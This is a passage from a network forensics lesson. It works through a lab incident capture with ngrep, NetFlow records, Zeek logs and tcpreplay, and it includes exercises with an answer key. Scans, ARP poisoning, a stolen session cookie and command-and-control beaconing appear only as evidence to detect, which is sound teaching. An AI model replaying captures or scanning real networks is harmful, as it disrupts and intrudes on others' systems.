tshark wrote every HTTP body to a file, and hashing sorts them into five distinct contents: the ten identical check-ins, the ten identical answers, three copies of the account page, the login form and the welcome page. Zeek's `files.log` describes the same files by type and size without keeping the bytes; it writes files to disk only when it's configured to. Hashing carved files is how you check them against threat intelligence later.

### Searching payloads with ngrep

ngrep is grep for packet payloads: a regular expression for the content plus a tcpdump-style filter for the packets. It answers "which packets contain this string?" faster than a display filter you have to build:

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Search packet payloads in the capture (-I) for session cookies on port 8080, quietly (-q), printing each line of a match (-W byline)
ngrep -q -I incident.pcap -W byline 'session=' 'tcp port 8080' | grep -E '^T |Cookie|User-Agent'
```

```text
T 10.20.40.10:8080 -> 10.20.30.70:37898 [AP] #6
Set-Cookie: session=ca924f8f143f6da8.
T 10.20.30.70:37906 -> 10.20.40.10:8080 [AP] #16
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0.
Cookie: session=ca924f8f143f6da8.
T 10.20.30.70:37916 -> 10.20.40.10:8080 [AP] #35
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0.
Cookie: session=ca924f8f143f6da8.
T 10.20.30.70:37916 -> 10.20.40.10:8080 [AP] #36
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0.
Cookie: session=ca924f8f143f6da8.
T 10.20.30.66:42018 -> 10.20.40.10:8080 [AP] #51
User-Agent: curl/8.5.0.
Cookie: session=ca924f8f143f6da8.
```

The cookie appears first in the server's `Set-Cookie`, then in every request that presented it. ngrep shows the poisoned request twice, in consecutive packets: the two copies seen in the last section. ngrep needs payloads, so it works on full captures only.

### Flow records: NetFlow and IPFIX

A **flow record** summarizes the packets that share a key, usually source and destination address and port and protocol, over a time window: counts of packets and bytes, the TCP flags seen, start and end times. Routers and switches export them in Cisco's NetFlow format or its standard successor **IPFIX** (RFC 7011, which numbers its messages one higher than NetFlow version 9 and listens on port 4739 by default). softflowd turns a capture into NetFlow records; nfcapd collects them and nfdump reads them:

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Write flows.sh: start a NetFlow collector on loopback port 9995, export the capture's flows to it as NetFlow v9, stop it
cat > flows.sh <<'SH'
ip link set lo up
nfcapd -w flows -p 9995 -b 127.0.0.1 > /dev/null 2>&1 & NFC=$!
sleep 1
softflowd -r incident.pcap -n 127.0.0.1:9995 -v 9 -p sf.pid -c sf.ctl > softflowd.txt 2>&1
sleep 1; kill $NFC; wait $NFC
SH
# Remove an earlier run's flow files, then run flows.sh in a namespace of its own (its loopback isn't the system's)
rm -rf flows && mkdir flows && unshare -rn bash flows.sh
# The flow records sent by atk, one line each (-q: no header or summary; -N: plain numbers)
nfdump -R flows -N -q -o 'fmt:%sa %sp %da %dp %flg %pkt %byt' 'src ip 10.20.30.66' | sort -k2n -k4n
# Flows to 198.51.100.20, aggregated by destination port (-A): flows, packets and bytes for each
nfdump -R flows -N -q -A dstip,dstport -o 'fmt:%da %dp %fl %pkt %byt' 'dst ip 198.51.100.20'
```

```text
     10.20.30.66  40000      10.20.40.10     22 ......S.        1       44
     10.20.30.66  40000      10.20.40.10     80 ......S.        1       44
     10.20.30.66  40000      10.20.40.10    443 ......S.        1       44
     10.20.30.66  40000      10.20.40.10   8080 .....RS.        2       84
     10.20.30.66  40001      10.20.40.10     22 ..U.P..F        1       40
     10.20.30.66  40001      10.20.40.10     80 ..U.P..F        1       40
     10.20.30.66  40001      10.20.40.10    443 ..U.P..F        1       40
     10.20.30.66  40001      10.20.40.10   8080 ..U.P..F        2       80
     10.20.30.66  42018      10.20.40.10   8080 ...AP.SF        6      440
   198.51.100.20   8080    10       70     5900
   198.51.100.20   4444     1       34     1821
```

The scan is still obvious: one-packet flows from one source port to several ports, with flags `S` or `UPF` (URG, PSH, FIN). The open port's SYN scan flow carries `RS`: a SYN and a reset in one record. The beacon is ten flows to 8080; the held-open session is one flow to 4444. Each record covers one direction, so a conversation is two records (nfdump's `-b` merges them).

What's gone matters as much. No URI, no cookie, no User-Agent, and nothing at all about ARP, which isn't IP. Flows a year later prove that 10.20.30.66 sent one-packet probes to the portal server and made one normal-looking connection to port 8080 afterward; they can't prove that connection carried rchen's session.

### Replaying a capture

**Traffic replay** sends the packets of a saved capture out of an interface again. tcpreplay does it at the recorded pace, a multiple of it (`-x`), or as fast as possible. It's how you test a sensor: replay a capture that holds a known attack and see whether a sensor listening on the far end (Zeek reads an interface with `zeek -i`) notices it. The lab gives it a two-ended virtual cable with nothing else attached:

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Write replay.sh: a cable with two ends (rp0, rp1); capture on rp1 while tcpreplay sends the capture into rp0 at 5 times its speed
cat > replay.sh <<'SH'
sysctl -qw net.ipv6.conf.all.disable_ipv6=1 net.ipv6.conf.default.disable_ipv6=1
ip link add rp0 type veth peer name rp1
ip link set rp0 up; ip link set rp1 up
tcpdump -Z root -i rp1 -w replayed.pcap 2>/dev/null & CAP=$!
sleep 2
tcpreplay -i rp0 -x 5 incident.pcap
sleep 1; kill $CAP; wait $CAP
SH
# Run it in a namespace of its own (IPv6 off there, so the cable adds no packets of its own); nothing reaches a real network
rm -f replayed.pcap && unshare -rn bash replay.sh
# Packet counts in the original and the replayed copy
capinfos -c incident.pcap replayed.pcap
```

```text
Actual: 277 packets (23044 bytes) sent in 5.06 seconds
Rated: 4547.4 Bps, 0.036 Mbps, 54.66 pps
Flows: 45 flows, 8.88 fps, 263 unique flow packets, 14 unique non-flow packets
Statistics for network device: rp0
	Successful packets:        277
	Failed packets:            0
	Truncated packets:         0
	Retried packets (ENOBUFS): 0
	Retried packets (EAGAIN):  0
File name:           incident.pcap
Number of packets:   277

File name:           replayed.pcap
Number of packets:   277
```

The two counts match: every packet arrived, at five times the recorded speed. tcpreplay doesn't rewrite anything: the same addresses, MACs and cookies leave the interface. Replay only into a lab interface. On a real network, replayed resets and ARP replies act on real machines.

### Check your understanding

4. Three weeks after an incident you have `conn.log` and flow records but no packets. Which of these can you still prove: (a) a host probed 500 ports of a server; (b) the stolen cookie's value; (c) a host made a connection to a server's port 443 that lasted six hours?
5. A host's `conn.log` shows 288 connections a day to one outside address, a few hundred bytes each, with a coefficient of variation of 0.05 in the gaps between them. What does the pattern suggest, and what would you check next?
6. Why must replayed traffic stay in a lab, even when the capture is your own?

## Common mistakes

**Reading `open|filtered` as open.** An Xmas scan's silence means open or dropped, and some systems answer every probe with a reset. Confirm with another kind of evidence, such as a SYN scan's SYN and ACK or a real connection in the logs.

**Trusting p0f's label more than its signature.** The database is old and small, and a sender controls every field p0f reads. Report what the signature shows ("a Linux stack", "nmap's SYN probe"), not a version.

**Calling every duplicate-address warning an attack.** tshark's warning only says two MACs claimed one address. A mistyped static address does the same. Look for the other marks: unrequested replies at a steady rate, and traffic that then flows through the new MAC with its TTL lowered.

**Asking flow records for payload.** Flows and `conn.log` keep who, when, how long and how much. Cookies, URIs and file contents need the full capture or an application log, so decide what to keep before the incident, not after.

**Replaying a capture onto a live network.** tcpreplay sends real packets with real addresses. Replay into a lab interface or a sensor's dedicated port, never a production segment.

## Try it

This takes about 30 minutes. Work in `~/m17lab/capture-security` as your ordinary user, with the capture and logs from the worked examples. Your times, ports and cookie values will differ from the ones shown; the answers say what should match. Each part gives its purpose, what to do, what you should see and what to do if you don't. Write your answers down, then compare them with Check your answers.

**Part A: read the records you have.** Parts 1 to 3 use files you already made.

1. Purpose: find the scanner from Zeek alone. Do: run the block. Which address has `REJ` connections, and how many?

**Linux**

```bash
# Go to Zeek's folder
cd ~/m17lab/capture-security/zeek
# Count connections by originator and state, most first
/opt/zeek/bin/zeek-cut id.orig_h conn_state < conn.log | sort | uniq -c | sort -rn
```

```text
     14 10.20.30.70	SF
      3 10.20.30.66	RSTR
      3 10.20.30.66	REJ
      1 10.20.30.66	SH
      1 10.20.30.66	SF
      1 10.20.30.66	RSTO
```

Expected: one address with `REJ`, `RSTR`, `RSTO` and `SH` lines; the workstation's lines are all `SF`. If it differs: if `conn.log` is missing, run the Zeek block again from `~/m17lab/capture-security/zeek`.

2. Purpose: see the poisoning end. Do: run the block, which lists the last ARP packets. Which MAC address answered the workstation's final question about 10.20.30.1?

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# The last four ARP packets: opcode (1 request, 2 reply), sender MAC, sender IP, target IP
tshark -r incident.pcap -Y arp -T fields -e arp.opcode -e arp.src.hw_mac -e arp.src.proto_ipv4 -e arp.dst.proto_ipv4 | tail -4
```

```text
2	02:00:00:00:30:66	10.20.30.1	10.20.30.70
2	02:00:00:00:30:66	10.20.30.1	10.20.30.70
1	02:00:00:00:30:70	10.20.30.70	10.20.30.1
2	02:00:00:00:30:01	10.20.30.1	10.20.30.70
```

Expected: a request from the workstation (opcode 1) and a reply (opcode 2) from one MAC. If it differs: if every reply comes from `:30:66`, the cache flush in `incident.sh` didn't run; run the incident block again.

3. Purpose: know what a flow can't say. Do: from the first nfdump table in "Flow records: NetFlow and IPFIX", find the record for the stolen session. What in that record shows the session was stolen? Expected: you can find the record, but not the theft. If you can't find it: it's the record from 10.20.30.66 to port 8080 with an ordinary source port.

**Part B: a slower beacon.** Part 4 builds a new capture.

4. Purpose: measure a beacon with more jitter. Do: run the block. It rebuilds the lab, captures eight check-ins about 3 seconds apart with up to 50% jitter, runs Zeek and prints the gaps. How do the mean and the coefficient of variation compare with the worked example's?

**Linux**

```bash
# Go to the lab folder
cd ~/m17lab/capture-security
# Write beacon2.sh: capture at the switch while ws checks in 8 times, about 3 seconds apart, with up to 50% jitter
cat > beacon2.sh <<'SH'
ip netns exec sw tcpdump -Z root -i br0 -w beacon2.pcap 2>/dev/null & CAP=$!
sleep 2
ip netns exec ws python3 beacon.py 8 3 0.5
sleep 1; kill $CAP; wait $CAP
SH
# Remove an earlier run's capture, then build the lab and run beacon2.sh inside it (about 30 seconds)
rm -f beacon2.pcap && unshare -rnm --propagation private bash -c 'mount -t tmpfs none /run && bash m17-sec-lab.sh bash beacon2.sh'
# Run Zeek on the new capture in a folder of its own
mkdir -p zeek2 && cd zeek2 && /opt/zeek/bin/zeek -C -r ../beacon2.pcap
# Keep the start times of connections to the command server's port 8080
/opt/zeek/bin/zeek-cut ts id.resp_h id.resp_p < conn.log | awk -F'\t' '$2 == "198.51.100.20" && $3 == 8080 {print $1}' > starts.txt
# Run the Python below: count, gaps, mean and coefficient of variation
python3 - <<'PY'
import statistics
ts = sorted(float(x) for x in open('starts.txt'))
gaps = [b - a for a, b in zip(ts, ts[1:])]
m = statistics.mean(gaps)
print(len(ts), 'check-ins; gaps', ' '.join('%.2f' % g for g in gaps))
print('mean %.2f s, stdev %.2f s, CV %.2f' % (m, statistics.stdev(gaps), statistics.stdev(gaps) / m))
PY
```

```text
8 check-ins; gaps 2.13 4.28 4.20 2.44 3.82 4.22 3.91
mean 3.57 s, stdev 0.90 s, CV 0.25
```

Expected: eight check-ins, a mean gap within a second of 3 seconds and a larger coefficient of variation than the worked example's. If it differs: fewer than eight lines means the capture stopped early; run the block again.

**Part C: read without a lab.** Part 5 is reasoning only.

5. Purpose: classify connections by history. Do: name what each `conn.log` line most likely is. (a) `S0`, history `S`, from one address to 2,000 ports of one server, the same second. (b) `REJ`, history `Sr`, many lines from one address to one port of many servers. (c) `SF`, history `ShADadFf`, from a workstation to a web server. (d) `OTH`, history `DdA`, in a capture started at 9:00 on a connection open since 8:00. Expected: four short answers. If it differs: compare each history with the letter table in "the capture through Zeek".

## Summary

- A SYN scan sends only the first handshake packet: SYN and ACK back means open, reset means closed, and the scanner's reset means no connection completes. Here a fixed source port, a window of 1024 and MSS as the only option marked nmap's probes.
- An Xmas scan sets FIN, PSH and URG. Closed ports answer with a reset; open ports stay silent (RFC 9293), so silence means open or filtered.
- p0f fingerprints senders from their SYNs without sending anything; trust its signature over its label, because its database is old and senders control the fields.
- ARP poisoning shows as one IP address claimed by two MACs, replies nobody asked for, and the victim's packets reappearing from the attacker's MAC with the TTL one lower.
- A hijacked session shows as one cookie from two addresses and two clients. Zeek keeps the addresses and clients for months, but not the cookie.
- Zeek's `conn_state` and `history` keep each scan probe, and its timestamps expose a beacon's rhythm; flow records keep counts and flags but no payload.
- ngrep searches payloads; tshark and Zeek list and carve files as NetworkMiner does; tcpreplay replays a capture into a sensor, in a lab only.

### Key terms

- **SYN scan:** A port scan that sends only a SYN to each port and judges it by the answer, never completing a connection; also called half-open scanning.
- **Xmas scan:** A port scan whose probes set FIN, PSH and URG, relying on closed ports to answer with a reset and open ports to stay silent.
- **Passive fingerprinting:** Identifying the system behind traffic from packets it sends anyway, such as its SYNs, without sending it anything.
- **Flow record:** A summary of the packets that share a key, such as addresses, ports and protocol, over a time window: counts, flags and times, no payload.
- **Traffic replay:** Sending the packets of a saved capture out of an interface again, unchanged, for example to test a sensor.
- **IPFIX:** The IETF standard for exporting flow records (RFC 7011), built on Cisco's NetFlow version 9.

## Check your answers

1. **A SYN scan, and the sender learned that 22 and 443 are open and the other 898 are closed.** SYN and ACK means a port listens; the sender's own reset instead of an ACK is the half-open scan. Reset and ACK from the server means closed.
2. **Any two of:** p0f's database is old and small, so it may hold no signature for that laptop's system and match the nearest one; the laptop may run software that crafts its own SYNs, as nmap does; a proxy between the laptop and the sensor opens connections of its own, so the SYN may be the proxy's.
3. **MAC A forwarded the packet as a router: it received it and sent it on, lowering the TTL.** Combined with ARP replies claiming the gateway's address from MAC A, it's an adversary-in-the-middle. On its own, it could also be a real router, so check which MAC the gateway's address should have.
4. **(a) and (c), not (b).** Each probe is a line in `conn.log` and a record in the flows, and a connection's duration is in both. The cookie's value lived only in the payload.
5. **A beacon: 288 a day is one every 5 minutes, and a CV of 0.05 is a timer, not a person.** Check what on the host makes the connections (Sysmon network events or the EDR), what the address is, and whether other hosts talk to it.
6. **Because replayed packets are real packets.** Resets can close real connections, ARP replies can poison real caches, and requests reach real servers with someone's cookies, wherever the interface leads.

**Try it answers**

1. **10.20.30.66, with 3 `REJ` connections.** The SYN scan's closed ports. Its `RSTR`, `RSTO` and `SH` lines are the Xmas probes and the SYN scan's open port; its one `SF` line is the stolen session.
2. **02:00:00:00:30:01, the router.** After the cache was cleared the workstation asked who has 10.20.30.1, and the real router answered, ending the poisoning.
3. **Nothing in it shows the theft.** It's an ordinary record: a few packets, flags `AP` plus SYN and FIN, a few hundred bytes. The cookie, the URI and the User-Agent aren't in a flow record. Only the capture, `http.log` (address and client) and the portal's log (session) connect it to rchen.
4. **The mean is within a second of 3 seconds and the CV is larger than the worked example's.** With 50% jitter the gaps can range from half to one and a half times the interval. Eight check-ins give only seven gaps, so one odd gap moves the CV a lot. A detector needs more check-ins than this, which real beacons provide over days.
5. (a) **A SYN scan whose probes got no answer at all**, or were dropped by a firewall. (b) **One address sweeping many servers for one port**, which most of them refuse: a worm or a scanner looking for one service. (c) **A normal web request**: handshake, data both ways, both sides closed. (d) **A connection already open when the capture began**: Zeek saw no SYN.

## Sources and further reading

Sources and facts checked as of December 2, 2026. Versions, defaults, dates and prices change; recheck anything time-sensitive before relying on it. The web pages below were read again on December 21, 2026.

- Nmap Project, Nmap Reference Guide: [Port Scanning Techniques](https://nmap.org/book/man-port-scanning-techniques.html): `-sS` (half-open, SYN and ACK open, reset closed, no answer filtered) and `-sN`, `-sF`, `-sX` (FIN, PSH and URG; reset closed, no answer open or filtered; systems that reset every probe). Local `man nmap` for `-Pn`, `-n`, `--max-retries` and `-g`. Accessed December 2, 2026.
- IETF, [RFC 9293: Transmission Control Protocol](https://www.rfc-editor.org/rfc/rfc9293.html) (2022): section 3.1 (the control bits) and 3.10.7 (a segment without RST to a closed port gets a reset; in LISTEN, other segments are dropped). Accessed December 2, 2026.
- Michal Zalewski, [p0f v3](https://lcamtuf.coredump.cx/p0f3/) (version 3.09b, small database) and the README shipped in Ubuntu's p0f package (`/usr/share/doc/p0f/README.gz`: the signature fields, `observed+distance` TTLs, tools with random TTLs). `p0f` usage text for `-r` and `-o`. Accessed December 2, 2026.
- Zeek Project, Zeek documentation: [conn.log](https://docs.zeek.org/en/master/reference/logs/conn.html), [http.log](https://docs.zeek.org/en/master/reference/logs/http.html) and [files.log](https://docs.zeek.org/en/master/reference/logs/files.html) (uid and fuid links, files written to disk only when configured). The `conn_state` and `history` tables are quoted from `base/protocols/conn/main.zeek` in Zeek 8.0.11; the `http.log` columns from its `#fields` line. Accessed December 2, 2026.
- IETF, [RFC 7011: Specification of the IP Flow Information Export (IPFIX) Protocol](https://www.rfc-editor.org/rfc/rfc7011.html) (2013): Flow, Flow Record, Exporter, Collector, the version number one above NetFlow version 9, port 4739. Accessed December 2, 2026.
- Local manual pages on WSL2 Ubuntu 24.04: `man softflowd` (reading pcap files, NetFlow versions 1, 5, 9 and 10), `nfcapd -h`, `man nfdump` (`-R`, `-A`, `-o fmt:`, `-b` bidirectional), `man ngrep` (`-I`, `-W byline`), `man tcpreplay` (`-x`).
- AppNeta, [tcpreplay manual](https://tcpreplay.appneta.com/reference/man/tcpreplay/): replaying captures at recorded speed, a multiple of it or top speed, for testing NIDS and other devices. Accessed December 2, 2026.
- Netresec, [NetworkMiner](https://www.netresec.com/?page=NetworkMiner): what it extracts (files, images, credentials, certificates, host inventory), no TLS decryption, Windows with Linux through Mono, free and professional editions. Accessed December 2, 2026.
- jpr5, [ngrep on GitHub](https://github.com/jpr5/ngrep): "grep applied to the network layer", payload regular expressions and BPF filters. Accessed December 2, 2026.
- Further reading: the rest of the Nmap Reference Guide and the Zeek log pages above, which cover the scan types and fields this lesson skipped.

---

Previous: [Correlating evidence](17-07_evidence-correlation.md) (Lesson 17.7)

[Module 17 overview](00_Module_overview.md)

Next: [Mission 17](99_Mission.md)
